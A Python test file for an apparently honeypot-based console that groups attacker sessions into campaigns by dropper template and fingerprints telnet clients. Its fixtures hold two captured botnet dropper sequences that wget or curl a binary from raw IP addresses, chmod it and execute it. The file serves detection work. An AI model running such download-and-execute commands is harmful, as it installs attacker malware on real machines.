"""The dropper template groups a campaign across rotating servers; the telnet negotiation is a
client fingerprint."""

from flensburg.console.actors import Actors
from flensburg.console.correlate import Analysis, Correlator, dropper_template
from flensburg.console.intel import client_identity

T = 1_800_000_000.0

_YESTERDAY = ["enable", "sh", "cd /tmp/OHBLVJ || cd /var/run",
              "wget http://201.110.91.207:56260/i || curl -O http://201.110.91.207:56260/i; "
              "chmod 777 i || (cp /bin/ls ii;cat i >ii); ./i; echo -e WLYYAAGS"]
_TODAY = ["enable", "sh", "cd /tmp/UZHCYW || cd /var/run",
          "wget http://115.50.0.72:56674/i || curl -O http://115.50.0.72:56674/i; "
          "chmod 777 i || (cp /bin/ls ii;cat i >ii); ./i; echo -e ADVMIJBR"]


def test_dropper_template_ignores_server_and_markers():
    a, b = dropper_template(_YESTERDAY), dropper_template(_TODAY)
    assert a and b and a[0] == b[0]  # same template despite different server, port and markers
    assert dropper_template(["ls", "ps", "uname -a"]) is None


def _session(corr, ip, commands, t):
    corr.observe({"ip": ip, "t": t, "k": "session", "a": "vps", "dp": 23,
                  "d": {"commands": commands, "logged_in": True}}, t)


def test_same_dropper_groups_a_campaign():
    corr = Correlator(10 ** 9)
    _session(corr, "203.0.113.1", _YESTERDAY, T)
    _session(corr, "198.51.100.2", _TODAY, T + 1)
    actors = Actors(corr)
    groups = Analysis.group_campaigns(actors.campaign_input(0, T + 100), 1)
    camps = actors.by_campaign(groups, {})
    assert camps and camps[0]["ips"] == 2  # two nodes, one campaign


def test_telnet_negotiation_is_a_client_fingerprint():
    ci = client_identity("session", {"telnet_neg": ["fe01", "fd18"]})
    assert ci and ci[0][0] == "telnet" and "fe01" in ci[0][1]
    assert client_identity("session", {}) == []
